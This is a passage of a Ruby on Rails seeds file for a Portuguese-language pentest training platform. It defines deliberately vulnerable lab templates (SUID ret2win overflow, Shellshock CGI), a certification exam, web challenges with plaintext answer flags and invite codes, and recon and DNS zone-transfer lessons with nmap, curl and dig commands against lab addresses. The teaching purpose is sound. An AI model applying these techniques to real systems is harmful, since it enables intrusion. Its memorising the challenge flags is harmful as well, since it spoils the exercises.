    }
  },
  {
    docker_image: "effront/lab-target-buffer-overflow:latest",
    attacker_image: nil,
    attacker_ram: nil,
    terminal_box: "target",
    shell_user: "student",
    allow_privilege_escalation: true,
    name: "Buffer Overflow e Exploração Binária",
    ram_limit: 512,
    exposed_ports: [],
    description: "Alvo de exploração binária onde o aluno abre um terminal real dentro da própria " \
                 "máquina, como usuário sem privilégio (student), e precisa explorar um binário C " \
                 "vulnerável a estouro de pilha. O /opt/challenge/vuln é SUID root, 64-bit, compilado " \
                 "sem canary e sem PIE, lê a entrada sem limite para um buffer pequeno e tem uma função " \
                 "win() nunca chamada pelo fluxo normal. O objetivo é achar o offset até o endereço de " \
                 "retorno, descobrir o endereço fixo de win() (no-PIE, imune a ASLR) e sobrescrever o " \
                 "RET com ele (ret2win), virando root e lendo a flag protegida em /root/flag.txt. Não " \
                 "há caixa atacante separada, o terminal já abre no alvo, com gcc, gdb, pwntools e binutils.",
    difficulty: "hard",
    category: "binary-exploitation",
    tags: %w[buffer-overflow binary-exploitation ret2win stack pwntools],
    technologies: %w[gcc gdb pwntools objdump],
    xp_reward: 200,
    learning_objectives: [
      "Entender o layout da pilha e como o endereço de retorno salvo pode ser sobrescrito",
      "Encontrar o offset até o endereço de retorno com um padrão cíclico",
      "Redirecionar a execução para uma função alvo com a técnica ret2win, imune a ASLR em binários no-PIE",
      "Explorar um binário SUID root para ler um arquivo protegido e obter um shell de root"
    ],
    lab_info: {
      "synopsis" => "Um cofre de senha legado com estouro de pilha e uma função win() escondida, à espera de quem monte o ret2win.",
      "who_for" => "Quem já tem shell em um alvo e quer aprender exploração binária, do offset ao desvio de execução.",
      "skills" => %w[buffer-overflow ret2win pwntools gdb]
    }
  },
  {
    docker_image: "effront/lab-target-cve-exploits:latest",
    attacker_image: "effront/lab-attacker-cve:latest",
    attacker_ram: 512,
    terminal_box: "attacker",
    allow_privilege_escalation: false,
    name: "CVE Exploits e Exploit Development",
    ram_limit: 256,
    exposed_ports: [8088],
    description: "Alvo que roda um serviço HTTP com um endpoint CGI interpretado por um bash " \
                 "4.3 pré-patch, vulnerável ao Shellshock (CVE-2014-6271). Um cabeçalho HTTP vira " \
                 "variável de ambiente no CGI e o parsing de função do bash vulnerável executa o " \
                 "payload, entregando execução remota de comando. O aluno fica na caixa atacante " \
                 "(com curl, nmap, netcat e python3), mapeia o serviço, explora manualmente via " \
                 "curl e, principalmente, conserta um PoC público quebrado de propósito em " \
                 "~/exploits/shellshock.py (IP, porta, caminho do CGI e prefixo de função errados) " \
                 "até ele rodar, lendo a flag em /var/www/flag. É o lab mais difícil da trilha e a " \
                 "essência do exploit development, pegar um PoC público e adaptá-lo para funcionar.",
    difficulty: "hard",
    category: "exploitation",
    tags: %w[cve shellshock rce exploit-development exploitation],
    technologies: %w[bash cgi curl python nmap],
    xp_reward: 220,
    learning_objectives: [
      "Identificar o serviço e a versão vulnerável e mapear o CVE correspondente (CVE-2014-6271)",
      "Entender como um cabeçalho HTTP vira variável de ambiente no CGI e aciona o parsing de função do bash",
      "Explorar o Shellshock manualmente via curl para obter RCE e ler a flag",
      "Pegar um PoC público quebrado e consertá-lo até funcionar, a habilidade central do exploit development"
    ],
    lab_info: {
      "synopsis" => "Um CGI legado sobre um bash 4.3 vulnerável, e um PoC público quebrado à espera de quem saiba consertá-lo.",
      "who_for" => "Quem já enumera serviços e quer aprender a mapear um CVE e adaptar um exploit público para o alvo real.",
      "skills" => %w[cve-mapping shellshock rce exploit-development]
    }
  },
  {
    docker_image: "effront/lab-target-linux-essencial:latest",
    attacker_image: nil,
    attacker_ram: nil,
    terminal_box: "target",
    shell_user: "student",
    allow_privilege_escalation: false,
    name: "Linux Essencial - Sandbox de Terminal",
    ram_limit: 256,
    exposed_ports: [],
    description: "Sandbox de pratica da trilha gratis Fundamentos de TI para Segurança. O aluno " \
                 "abre um terminal Linux real dentro de uma maquina Debian amigavel, como o usuario " \
                 "sem privilegio student, e treina os comandos da aula Linux Essencial em um home " \
                 "preparado com pastas para navegar, arquivos de texto para ler, um log para filtrar " \
                 "com grep e pipe, permissoes para inspecionar e uma missao progressiva que termina " \
                 "num cofre escondido numa pasta oculta, com uma flag didatica de recompensa. Nao ha " \
                 "exploracao, vulnerabilidade nem SUID, e so pratica de linha de comando para iniciante.",
    difficulty: "foundational",
    category: "fundamentals",
    tags: %w[linux terminal fundamentos linha-de-comando],
    technologies: %w[bash coreutils grep find],
    xp_reward: 80,
    learning_objectives: [
      "Navegar no sistema de arquivos com pwd, cd e ls, inclusive vendo arquivos ocultos",
      "Ler arquivos de texto com cat, head, tail e less",
      "Buscar conteudo com grep e arquivos com find, encadeando comandos por pipe",
      "Inspecionar e alterar permissoes dos proprios arquivos com ls -l e chmod"
    ],
    lab_info: {
      "synopsis" => "Uma maquina Linux acolhedora onde cada comando da aula vira pratica, ate abrir um cofre escondido no proprio home.",
      "who_for" => "Quem esta comecando e quer ganhar confianca no terminal Linux antes de seguir no curso.",
      "skills" => %w[navegacao-de-arquivos leitura-de-arquivos grep-e-find permissoes]
    }
  },
  {
    docker_image: "effront/lab-target-cracking:latest",
    attacker_image: nil,
    attacker_ram: nil,
    terminal_box: "target",
    shell_user: "student",
    allow_privilege_escalation: false,
    name: "Quebra de Hashes - Lab por Sessão",
    # hashcat + pocl (OpenCL) sobem ~550 MB de RSS so pra inicializar o backend.
    # Com 512 MB o container era morto por OOM antes de quebrar qualquer hash
    # (confirmado em prod: oom-kill do hashcat, anon-rss ~510 MB no limite de 512).
    # 1024 MB da folga para o ataque de dicionario rodar ate o fim (10/10).
    ram_limit: 1024,
    exposed_ports: [],
    description: "Lab de quebra de senhas onde o aluno abre um terminal real dentro da própria " \
                 "máquina, como usuário sem privilégio (student), e recebe um conjunto de hashes " \
                 "MD5 ÚNICO da sua sessão em ~/hashes.txt (formato usuario:hash). Com hashcat e a " \
                 "wordlist em /opt/lab/wordlist.txt, o aluno quebra os hashes e submete cada senha " \
                 "nas tarefas da room. Como os hashes são gerados por sessão, não adianta copiar a " \
                 "resposta de outro aluno (anti-cola). O gabarito nunca fica na máquina, só os hashes, " \
                 "quem confere a resposta é a plataforma.",
    difficulty: "easy",
    category: "password-cracking",
    tags: %w[password-cracking hashcat md5 wordlist anti-cola],
    technologies: %w[hashcat md5 wordlist],
    xp_reward: 120,
    learning_objectives: [
      "Entender o formato usuario:hash e identificar o tipo de hash (MD5 raw, hashcat -m 0)",
      "Rodar um ataque de dicionário com hashcat usando uma wordlist",
      "Recuperar senhas fracas a partir de seus hashes e associá-las a cada usuário"
    ],
    lab_info: {
      "challenge_kind" => "cracking-md5",
      "synopsis" => "Um conjunto de hashes MD5 só seu, uma wordlist e o hashcat, à espera de quem saiba montar o ataque de dicionário.",
      "who_for" => "Quem está aprendendo autenticação e quer praticar quebra de senhas de verdade, com hashes únicos por sessão.",
      "skills" => %w[password-cracking hashcat wordlist md5]
    }
  }
].each do |attrs|
  template = LabTemplate.find_or_create_by!(docker_image: attrs[:docker_image]) do |t|
    t.name = attrs[:name]
    t.ram_limit = attrs[:ram_limit]
    t.exposed_ports = attrs[:exposed_ports]
    t.difficulty = attrs[:difficulty]
  end
  template.update!(
    description: attrs[:description],
    # ram_limit tambem no update! (nao so no bloco de criacao) para o seed ser a
    # fonte de verdade e corrigir linhas ja existentes em prod no proximo deploy.
    ram_limit: attrs[:ram_limit],
    difficulty: attrs[:difficulty],
    category: attrs[:category],
    tags: attrs[:tags],
    technologies: attrs[:technologies],
    xp_reward: attrs[:xp_reward],
    learning_objectives: attrs[:learning_objectives],
    lab_info: attrs[:lab_info],
    exposed_ports: attrs[:exposed_ports],
    attacker_image: attrs[:attacker_image],
    attacker_ram: attrs[:attacker_ram],
    terminal_box: attrs[:terminal_box] || "attacker",
    shell_user: attrs[:shell_user],
    allow_privilege_escalation: attrs.fetch(:allow_privilege_escalation, false),
    banner: lab_banners[attrs[:docker_image]],
    released_at: template.released_at || Time.current
  )
end

%w[effront01 effront02 effront03].each do |token|
  InviteCode.find_or_create_by!(token: token) do |c|
    c.max_uses = 1
  end
end

# --- ECWP Certification (ex-EWPT; renomeada para diferenciar da marca eWPT da INE) ---

# Migracao idempotente: registro antigo (slug "ewpt") passa a "ecwp".
Certification.find_by(slug: "ewpt")&.update!(slug: "ecwp")

ecwp_cert = Certification.find_or_create_by!(slug: "ecwp") do |c|
  c.title = "Effront Certified Web Pentester"
  c.abbreviation = "ECWP"
  c.badge_image_url = "/badges/ECWPBadge.webp"
  c.description = "Certificação prática de pentest web. O candidato realiza um engagement completo " \
                  "em ambiente controlado com múltiplas aplicações vulneráveis, submete flags e " \
                  "entrega um relatório profissional.\n" \
                  "Aprovação exige mínimo de 70% das flags e relatório adequado."
  c.required_path = LearningPath.find_by(slug: "pentest-web")
  c.exam_duration_days = 7
  c.report_deadline_days = 7
  c.passing_score = 70
  c.retake_start_deadline_days = 14
  c.voucher_price = 299.00
  c.voucher_max_attempts = 2
  c.voucher_validity_days = 365
  c.status = :published
end

# Mantem titulo/sigla em dia mesmo em registro ja existente (o bloco acima so roda na criacao).
ecwp_cert.update!(
  title: "Effront Certified Web Pentester",
  abbreviation: "ECWP",
  badge_image_url: "/badges/ECWPBadge.webp"
)

# Renomeia o ExamEnvironment antigo se existir. docker_compose_file e caminho de infra
# no servidor de lab (exam-ewpt-v1); mantido ate renomear o dir no servidor.
ExamEnvironment.find_by(certification: ecwp_cert, name: "EWPT Exam v1")&.update!(name: "ECWP Exam v1")

ExamEnvironment.find_or_create_by!(certification: ecwp_cert, name: "ECWP Exam v1") do |env|
  env.docker_compose_file = "exam-ewpt-v1/docker-compose.yml"
  env.target_apps = [
    { name: "E-commerce App", internal_port: 80, description: "PHP/Laravel e-commerce" },
    { name: "Blog CMS", internal_port: 80, description: "Node.js blog platform" },
    { name: "REST API", internal_port: 8080, description: "Python/Flask REST API" },
    { name: "Admin Panel", internal_port: 3000, description: "Rails admin dashboard" },
    { name: "Corporate Portal", internal_port: 8443, description: "Java/Spring portal" }
  ]
  env.flags = [
    { label: "E-commerce - SQL Injection", points: 10, order: 1 },
    { label: "E-commerce - Auth Bypass", points: 10, order: 2 },
    { label: "E-commerce - IDOR", points: 10, order: 3 },
    { label: "Blog - Stored XSS", points: 10, order: 4 },
    { label: "Blog - File Upload RCE", points: 15, order: 5 },
    { label: "API - Broken Authentication", points: 10, order: 6 },
    { label: "API - Mass Assignment", points: 10, order: 7 },
    { label: "Admin - Logic Flaw", points: 10, order: 8 },
    { label: "Admin - Privilege Escalation", points: 15, order: 9 },
    { label: "Portal - SSRF", points: 10, order: 10 },
    { label: "Portal - XXE", points: 10, order: 11 },
    { label: "Portal - Deserialization", points: 15, order: 12 }
  ]
  env.ram_limit_mb = 4096
  env.status = :active
end

# --- Challenges efêmeros (bite-size, sem VPN) ---

[
  {
    slug: "cookie-monster",
    name: "Cookie Monster",
    category: "web",
    difficulty: "easy",
    description: "Um cookie de sessão mal assinado guarda o caminho para a área administrativa.",
    xp_reward: 50,
    tags: ["broken-access-control", "session"],
    technologies: %w[php],
    docker_image: "effront/chal-cookie-monster:latest", # TODO: imagem real do challenge
    exposed_port: 80,
    flag: "EFFRONT{c00kie_m0nster_wants_the_4dmin}" # flag crua (placeholder) para referencia
  },
  {
    slug: "template-whisperer",
    name: "Template Whisperer",
    category: "web",
    difficulty: "medium",
    description: "O campo de nome é renderizado em um template server-side, encontre o caminho até a flag.",
    xp_reward: 120,
    tags: %w[ssti rce],
    technologies: %w[python flask],
    docker_image: "effront/chal-template-whisperer:latest", # TODO: imagem real do challenge
    exposed_port: 5000,
    flag: "EFFRONT{ssti_wh1spers_turned_into_rce}" # flag crua (placeholder) para referencia
  },
  {
    slug: "upload-and-away",
    name: "Upload and Away",
    category: "web",
    difficulty: "medium",
    description: "O formulário de avatar valida pouco, suba algo que o servidor não deveria executar.",
    xp_reward: 110,
    tags: ["file-upload", "rce"],
    technologies: %w[nodejs],
    docker_image: "effront/chal-upload-and-away:latest", # TODO: imagem real do challenge
    exposed_port: 3000,
    flag: "EFFRONT{upl04d_the_shell_and_away_we_go}" # flag crua (placeholder) para referencia
  }
].each do |attrs|
  challenge = Challenge.find_or_create_by!(slug: attrs[:slug]) do |c|
    c.name = attrs[:name]
    c.category = attrs[:category]
    c.difficulty = attrs[:difficulty]
    c.description = attrs[:description]
    c.xp_reward = attrs[:xp_reward]
    c.is_free = true
    c.tags = attrs[:tags]
    c.technologies = attrs[:technologies]
    c.status = :published
    c.released_at = Time.current
  end

  challenge.update!(
    docker_image: attrs[:docker_image],
    exposed_port: attrs[:exposed_port],
    flag_digest: Digest::SHA256.hexdigest(attrs[:flag])
  )
end

# --- Outcomes da trilha Pentest Web ---

LearningPath.find_by(slug: "pentest-web")&.update!(
  outcomes: [
    "Explorar as principais classes de vulnerabilidades web do OWASP Top 10",
    "Encadear falhas para alcançar execução remota de código",
    "Escrever relatórios técnicos com evidência e mitigação"
  ]
)

# --- Aulas web faltantes (XXE, SSTI, upload, LFI, desserialização, NoSQL/LDAP, open redirect, SQLi blind, command injection) ---

load File.join(__dir__, "seeds", "web_vulns.rb")
load File.join(__dir__, "seeds", "content_gaps.rb")

# --- Correcao de pre-requisitos que apontavam para aulas futuras ---
# Idempotente: casa o texto exato e vira no-op apos aplicado (ou se o conteudo
# base ainda nao existir). Roda depois do carregamento de conteudo.
load File.join(__dir__, "seeds", "prereq_fixes.rb")
load File.join(__dir__, "seeds", "path_order_fixes.rb")

# --- Content packs assinados (F1) ---
# Chave publica da plataforma: registrada so quando o PEM e fornecido via ENV
# (material publico, nunca a chave privada). Fingerprint derivada pelo modelo.
platform_pem = ENV["CONTENT_PACK_PUBLIC_KEY"].presence
if platform_pem
  fingerprint = ContentPackKey.fingerprint_for(platform_pem)
  ContentPackKey.find_or_create_by!(fingerprint: fingerprint) do |k|
    k.name = "Plataforma Effront"
    k.public_key = platform_pem
    k.owner_email = "conteudo@effront.gg"
  end
  Rails.logger.debug { "ContentPackKey da plataforma registrada (#{fingerprint[0..15]})" }
else
  Rails.logger.debug { "CONTENT_PACK_PUBLIC_KEY ausente, chave da plataforma nao registrada" }
end

# Pack seed de referencia (draft) para o catalogo e para desenvolvimento.
ContentPack.find_or_create_by!(slug: "fundamentos-pack") do |p|
  p.name = "Fundamentos de Seguranca"
  p.description = "Pack de referencia com aulas de fundamentos de seguranca ofensiva"
  p.author = "Effront Academy"
  p.access_level = :free
  p.status = :draft
end

# --- WebLab: liga specs declarativos (web/app/lib/weblab/fixtures/<slug>.json) a aulas ---
# Merge idempotente da chave "weblab" no front_matter da versao publicada. Nao
# mexe em room_mode/tasks nem recria versao, e roda a cada deploy via db:seed.
weblab_wiring = {
  "sqli" => "banco-sqli",
  "xss" => "blog-xss",
  "lfi-path-traversal" => "arquivos-lfi",
  "command-injection" => "painel-cmdi",
  "ssti-server-side-template-injection" => "render-ssti",
  "xxe-xml-external-entity" => "importador-xxe",
  "open-redirect" => "portal-redirect",
  "idor" => "loja-idor",
  "idor-bola" => "loja-idor",
  "ssrf" => "ssrf-nuvem",
  "nosql-ldap-injection" => "portal-corp",
  "autenticacao-gestao-sessao" => "portal-rh",
  "jwt-oauth-oidc" => "api-tokens",
  "csrf-cors-same-origin" => "intranet-csrf",
  "mass-assignment-escalada" => "saas-perfil",
  "account-takeover-reset" => "webmail-reset",
  "seguranca-api-key-leaks" => "corp-api",
  "fundamentos-da-web" => "intro-web",
  "enumeracao-web" => "descoberta-rotas",
  "information-disclosure" => "vazamento-dados",
  "api-graphql-avancado" => "api-graphql",
  "request-smuggling-cache-poisoning" => "cache-poison",
  "llm-security-prompt-injection" => "chat-ia",
  "file-upload-inseguro" => "upload-inseguro",
  "desserializacao-insegura" => "deserial-insegura",
  "dns-http-https" => "intro-http",
  "colisao-hash-jwt" => "api-tokens",
  "modelo-tcpip" => "rede-tcpip",
  "sqli-blind-time-based" => "banco-sqli-blind"
}
weblab_wiring.each do |lesson_slug, weblab_slug|
  lesson = Lesson.find_by(slug: lesson_slug)
  next unless lesson

  version = lesson.lesson_versions.where(status: :published).order(created_at: :desc).first
  next unless version

  fm = version.front_matter || {}
  next if fm["weblab"] == weblab_slug

  version.update!(front_matter: fm.merge("weblab" => weblab_slug))
end

# --- Lab real de recon na aula nmap-basico ---
# Liga o LabTemplate "Recon Nmap" (atacante com terminal real + alvo) a aula.
# Roda DEPOIS do carregamento de conteudo: mescla as chaves do lab no front_matter
# da versao publicada atual (mesmo padrao do weblab acima). Se a aula estiver sem
# conteudo (gap em prod), publica uma versao minima ja com o lab.
recon_lab_extras = {
  "lab" => true,
  "checklist" => [
    "Abrir a aba Lab e iniciar o ambiente",
    "No terminal, descobrir a sua rede com ip -o addr",
    "Escanear o alvo e listar as portas abertas",
    "Rodar nmap -sV e anotar serviços e versões",
    "Acessar o serviço web e ler o robots.txt",
    "Encontrar o caminho escondido citado no robots.txt"
  ],
  "hints" => [
    "O alvo está na mesma /24 do seu atacante. Veja seu IP com ip -o addr e varra a rede.",
    "O nmap só cobre as 1000 portas mais comuns por padrão. Use -p- para varrer todas, inclusive as altas.",
    "nmap -sV tenta identificar serviço e versão pelo banner de cada porta.",
    "curl http://ALVO:8080/robots.txt revela caminhos que o site pede para não indexar."
  ],
  "resources" => [
    { "title" => "Nmap - Referência oficial", "url" => "https://nmap.org/book/man.html" },
    { "title" => "OWASP WSTG - Coleta de informações", "url" => "https://owasp.org/www-project-web-security-testing-guide/" }
  ]
}

# Ferramentas de Recon reusa o alvo de recon (sem imagem nova). Alem do lab_type,
# precisa de front_matter.lab para o painel de lab real renderizar (isRealLab checa
# lab). A aula Modelo TCP/IP deixou de reusar este lab e virou WebLab de rede
# (fixture rede-tcpip, ligada no weblab_wiring acima e limpa no bloco logo abaixo).
recon_reuse = {
  "ferramentas-recon" => {
    "objectives" => [
      "Usar as ferramentas de reconhecimento contra um alvo real",
      "Comparar a saida de ferramentas diferentes sobre o mesmo alvo",
      "Montar um panorama inicial do alvo a partir dos achados"
    ],
    "checklist" => [
      "Descobrir as portas abertas com o nmap",
      "Levantar servicos e versoes com nmap -sV",
      "Rodar os scripts padrao do nmap com nmap -sC",
      "Enumerar o servico web, se houver",
      "Cruzar os achados das ferramentas",
      "Registrar o resumo do reconhecimento"
    ],
    "hints" => [
      "Comece por nmap <alvo> para o mapa de portas",
      "nmap -sV -sC <alvo> junta versao e scripts padrao",
      "Para web, use whatweb http://<alvo> ou curl -I http://<alvo>",
      "Anote cada servico com a sua porta e versao",
      "Use os achados para decidir o proximo passo do recon"
    ]
  }
}
recon_reuse_resources = [
  { "title" => "Nmap - Referencia oficial", "url" => "https://nmap.org/book/man.html" },
  { "title" => "OWASP WSTG - Coleta de informacoes", "url" => "https://owasp.org/www-project-web-security-testing-guide/" }
]
recon_reuse.each do |reuse_slug, reuse_extras|
  reuse_lesson = Lesson.find_by(slug: reuse_slug)
  next unless reuse_lesson

  reuse_lesson.update!(lab_type: "Recon Nmap")
  reuse_version = reuse_lesson.lesson_versions.where(status: :published).order(created_at: :desc).first
  next unless reuse_version

  reuse_version.update!(
    front_matter: reuse_version.front_matter.merge("lab" => true, "resources" => recon_reuse_resources).merge(reuse_extras)
  )
end

# modelo-tcpip deixou de ser lab real de recon e virou WebLab de rede (fixture
# rede-tcpip, ligada no weblab_wiring acima). Normaliza o front_matter do estado
# atual: tira o residuo "lab" do lab real antigo e alinha objectives/checklist/
# hints/resources as rotas reais do WebLab (/camadas, /portas, /tcp-vs-udp,
# /pacote), apagando qualquer placeholder antigo (por exemplo checklist ["x"] ou
# os textos de scanner/Repeater do recon). Preserva a chave "weblab" que o wiring
# colocou. Idempotente: so grava quando o front_matter realmente muda.
tcpip_lesson = Lesson.find_by(slug: "modelo-tcpip")
if tcpip_lesson
  tcpip_lesson.update!(lab_type: nil) if tcpip_lesson.lab_type.present?
  tcpip_version = tcpip_lesson.lesson_versions.where(status: :published).order(created_at: :desc).first
  if tcpip_version
    tcpip_fm = (tcpip_version.front_matter || {}).except("lab")
    tcpip_fm["objectives"] = [
      "Relacionar cada camada do modelo TCP/IP ao seu papel na comunicação",
      "Entender o que são portas e como elas identificam serviços",
      "Diferenciar TCP de UDP e saber quando cada um é usado"
    ]
    tcpip_fm["checklist"] = [
      "Abrir a rota /camadas e identificar as quatro camadas do modelo TCP/IP",
      "Abrir a rota /portas e relacionar cada porta ao seu serviço",
      "Abrir a rota /tcp-vs-udp e comparar os dois protocolos de transporte",
      "Explorar a rota /pacote e ver como os dados descem pelas camadas"
    ]
    tcpip_fm["hints"] = [
      "Comece por /camadas: digite o caminho na barra de endereço do navegador do lab",
      "Cada porta aberta em /portas corresponde a um serviço da camada de aplicação",
      "Em /tcp-vs-udp lembre: HTTP e SSH usam TCP, enquanto DNS e NTP usam UDP",
      "Procure o marcador destacado no corpo de cada página para confirmar o objetivo"
    ]
    tcpip_fm["resources"] = [
      { "title" => "Modelo TCP/IP - RFC 1122 (IETF)", "url" => "https://www.rfc-editor.org/rfc/rfc1122" },
      { "title" => "Service Names and Port Numbers (IANA)", "url" => "https://www.iana.org/assignments/service-names-port-numbers/service-names-port-numbers.xhtml" }
    ]
    tcpip_version.update!(front_matter: tcpip_fm) if tcpip_version.front_matter != tcpip_fm
  end
end

# Aulas de ferramentas/metodologia dos fundamentos viram rooms (exercicio
# interativo). O lab_type "DVWA"/"WebGoat" era residuo de import antigo e, sem
# front_matter.lab, nao renderizava painel nenhum; limpamos para ficarem rooms
# puras (sem o machine card de um lab web que nao esta configurado como lab real).
%w[metodologias docker-labs-vulneraveis burp-suite-proxy].each do |room_only_slug|
  Lesson.find_by(slug: room_only_slug)&.update!(lab_type: nil)
end

recon_lesson = Lesson.find_by(slug: "nmap-basico")
if recon_lesson
  recon_lesson.update!(lab_type: "Recon Nmap")
  recon_version = recon_lesson.lesson_versions.where(status: :published).order(created_at: :desc).first

  if recon_version
    recon_fm = recon_version.front_matter || {}
    recon_version.update!(front_matter: recon_fm.merge(recon_lab_extras)) unless recon_fm["lab"] == true
  else
    recon_body = <<~RECON
      # Nmap: varredura básica

      Todo teste de intrusão começa por reconhecimento, a fase em que você aprende o
      máximo possível sobre o alvo antes de tocar em qualquer coisa. No reconhecimento
      ativo você interage diretamente com a máquina, e a primeira pergunta é sempre a
      mesma: quais portas estão abertas, e que serviços respondem nelas.

      Nesta aula você usa o terminal real embutido, uma caixa de ferramentas Linux que
      roda na mesma rede isolada do alvo. Abra a aba **Lab**, inicie o ambiente e espere
      o terminal conectar.

      ## Descobrindo a rede

      Antes de escanear, descubra onde você está. No terminal do atacante:

      ```bash
      ip -o addr
      ```

      Isso mostra o seu endereço na rede isolada. O alvo está na mesma sub-rede `/24`,
      então basta varrer os vizinhos para encontrá-lo.

      ## Escaneando portas

      O nmap é o padrão de fato para descoberta de portas. Uma varredura simples:

      ```bash
      nmap 10.13.0.0/24
      ```

      Por padrão, o nmap testa apenas as 1000 portas mais comuns. Este alvo usa portas
      altas de propósito, então varra todas para não perder nada:

      ```bash
      nmap -p- 10.13.0.10
      ```

      Troque o endereço pelo IP real do alvo que você encontrou. A opção `-p-` cobre as
      65535 portas, o que é mais lento, mas revela serviços escondidos em portas incomuns.

      ## Identificando serviços e versões

      Saber que uma porta está aberta é só metade da história. O que importa é o que roda
      nela. A detecção de versão lê o banner de cada serviço:

      ```bash
      nmap -sV -p 8080,2121,2222,7777 10.13.0.10
      ```

      Anote cada serviço e versão. Um banner como `vsftpd 3.0.3` ou `OpenSSH_9.2p1` é o
      ponto de partida para pesquisar vulnerabilidades conhecidas mais tarde. Nesta aula o
      foco é mapear, não explorar.

      ## Enumerando o serviço web

      A porta `8080` responde HTTP. Comece pelo que o próprio site entrega de graça:

      ```bash
      curl -i http://10.13.0.10:8080/
      curl http://10.13.0.10:8080/robots.txt
      ```

      O `robots.txt` lista caminhos que o site pede para os buscadores não indexarem, o
      que, ironicamente, costuma apontar justamente para as áreas mais interessantes.
      Acesse o caminho escondido citado lá e veja o que ele revela sobre a aplicação.

      ## O que registrar

      Reconhecimento bem feito vira documentação. Ao final, você deve ter uma lista com
      as portas abertas do alvo, o serviço e a versão de cada uma, e os caminhos web
      descobertos. Essa é exatamente a base que um pentester leva para a próxima fase, a
      de exploração, e o hábito de registrar tudo desde o início é o que separa um teste
      organizado de uma caçada no escuro.
    RECON

    recon_html = Content::MarkdownSanitizer.call(Content::MarkdownParser.call(recon_body))
    LessonVersion.create!(
      lesson: recon_lesson,
      content_raw: recon_body,
      content_html: recon_html,
      checksum: Digest::SHA256.hexdigest(recon_body),
      git_sha: "seed-recon-nmap-v1",
      front_matter: recon_lab_extras,
      status: :published
    )
  end
end

# --- Lab real de enumeração DNS na aula enumeracao-dns ---
# Liga o LabTemplate "Enumeração DNS" (atacante com terminal real + alvo DNS) a aula.
# Mesmo padrao do recon: mescla as chaves do lab no front_matter da versao publicada
# atual. Se a aula estiver sem conteudo (gap em prod), publica uma versao minima ja
# com o lab. O alvo serve a zona acme.local em 5333 (TCP/UDP) com AXFR liberado.
dns_lab_extras = {
  "lab" => true,
  "objectives" => [
    "Entender o que um servidor DNS autoritativo responde e quais tipos de registro existem",
    "Consultar registros de uma zona com dig numa porta não padrão",
    "Reconhecer a má configuração que permite transferência de zona (AXFR) a qualquer cliente",
    "Baixar a zona inteira e mapear hosts internos que não apareciam nas consultas comuns",
    "Documentar a superfície interna descoberta como base para as próximas fases do pentest"
  ],
  "checklist" => [
    "Abrir a aba Lab e iniciar o ambiente",
    "No terminal, descobrir a sua rede com ip -o addr e localizar o alvo",
    "Consultar os registros SOA e NS da zona acme.local na porta 5333",
    "Resolver alguns nomes conhecidos (www, mail) com dig",
    "Testar a transferência de zona (AXFR) contra o alvo",
    "Listar os hosts internos revelados (intranet, vpn, backup) e ler a pista no registro TXT"
  ],
  "hints" => [
    "O alvo está na mesma /24 do seu atacante. Veja seu IP com ip -o addr e identifique o vizinho.",
    "O serviço DNS não está na porta 53, e sim numa porta alta (5333). O dig aceita -p para escolher a porta.",
    "Comece pelo básico: dig @ALVO -p 5333 acme.local SOA e dig @ALVO -p 5333 acme.local NS mostram a autoridade da zona.",
    "Transferência de zona (AXFR) copia todos os registros de uma vez. Servidores bem configurados a recusam, este não.",
    "O comando exato é: dig @ALVO -p 5333 acme.local AXFR (troque ALVO pelo IP do alvo)."
  ],
  "resources" => [
    { "title" => "RFC 5936 - DNS Zone Transfer Protocol (AXFR)", "url" => "https://www.rfc-editor.org/rfc/rfc5936" },
    { "title" => "RFC 1035 - Domain Names: Implementation and Specification", "url" => "https://www.rfc-editor.org/rfc/rfc1035" },
    { "title" => "OWASP WSTG - Enumerar infraestrutura e DNS", "url" => "https://owasp.org/www-project-web-security-testing-guide/" }
  ]
}

dns_lesson = Lesson.find_by(slug: "enumeracao-dns")
if dns_lesson
  dns_lesson.update!(lab_type: "Enumeração DNS")
  dns_version = dns_lesson.lesson_versions.where(status: :published).order(created_at: :desc).first

  if dns_version
    dns_fm = dns_version.front_matter || {}
    dns_version.update!(front_matter: dns_fm.merge(dns_lab_extras)) unless dns_fm["lab"] == true
  else
    dns_body = <<~DNS
      # Enumeração DNS e transferência de zona

      O DNS é a agenda de endereços da internet, e também de cada rede interna. Quando
      você mapeia os registros de um domínio, descobre quais hosts existem, para onde
      apontam e, muitas vezes, nomes que deveriam ser privados como `intranet`, `vpn` ou
      `backup`. Por isso a enumeração DNS é um dos primeiros passos do reconhecimento.

      Nesta aula você usa o terminal real embutido, uma caixa de ferramentas Linux que
      roda na mesma rede isolada do alvo. Abra a aba **Lab**, inicie o ambiente e espere
      o terminal conectar. O alvo serve a zona fictícia `acme.local`.

      ## Descobrindo o alvo

      Antes de consultar, descubra onde você está e quem é o vizinho:

      ```bash
      ip -o addr
      ```

      O alvo está na mesma sub-rede `/24`. Ele não usa a porta 53 padrão, e sim a porta
      alta `5333`, então todas as consultas precisam de `-p 5333`.

      ## Consultas básicas

      Comece pela autoridade da zona, o registro SOA, e pelos servidores de nomes (NS):

      ```bash
      dig @ALVO -p 5333 acme.local SOA
      dig @ALVO -p 5333 acme.local NS
      ```

      Troque `ALVO` pelo IP real que você encontrou. Depois resolva alguns nomes que você
      imagina existir:

      ```bash
      dig @ALVO -p 5333 www.acme.local A +short
      dig @ALVO -p 5333 mail.acme.local A +short
      ```

      Adivinhar nome por nome é lento e incompleto. Existe uma forma de baixar tudo de uma
      vez, quando o servidor permite.

      ## Transferência de zona (AXFR)

      A transferência de zona foi feita para sincronizar servidores secundários com o
      primário: ela entrega a zona inteira de uma vez. Em produção, o primário só deve
      aceitar AXFR dos secundários autorizados. Quando essa restrição falta, qualquer um
      copia todos os registros, o que é exatamente o caso aqui:

      ```bash
      dig @ALVO -p 5333 acme.local AXFR
      ```

      A resposta começa e termina com o SOA e, no meio, traz todos os registros da zona.
      Repare nos nomes internos que não apareciam antes, como `intranet.acme.local`,
      `vpn.acme.local` e `backup.acme.local`, e leia o registro TXT escondido: ele guarda
      uma pista para a próxima fase.

      ## O que registrar

      Enumeração bem feita vira documentação. Ao final, você deve ter a lista completa de
      hosts da zona `acme.local`, os IPs internos de cada um e a pista do registro TXT.
      Essa é a superfície interna que um pentester leva para a fase seguinte, e o AXFR
      liberado é uma falha de configuração real: em produção, restrinja a transferência de
      zona apenas aos servidores secundários autorizados.
    DNS

    dns_html = Content::MarkdownSanitizer.call(Content::MarkdownParser.call(dns_body))
    LessonVersion.create!(
      lesson: dns_lesson,
      content_raw: dns_body,
      content_html: dns_html,
      checksum: Digest::SHA256.hexdigest(dns_body),
      git_sha: "seed-enumeracao-dns-v1",
      front_matter: dns_lab_extras,
      status: :published
    )
  end
end

# --- Lab real de subdominios na aula subdominios-superficie ---
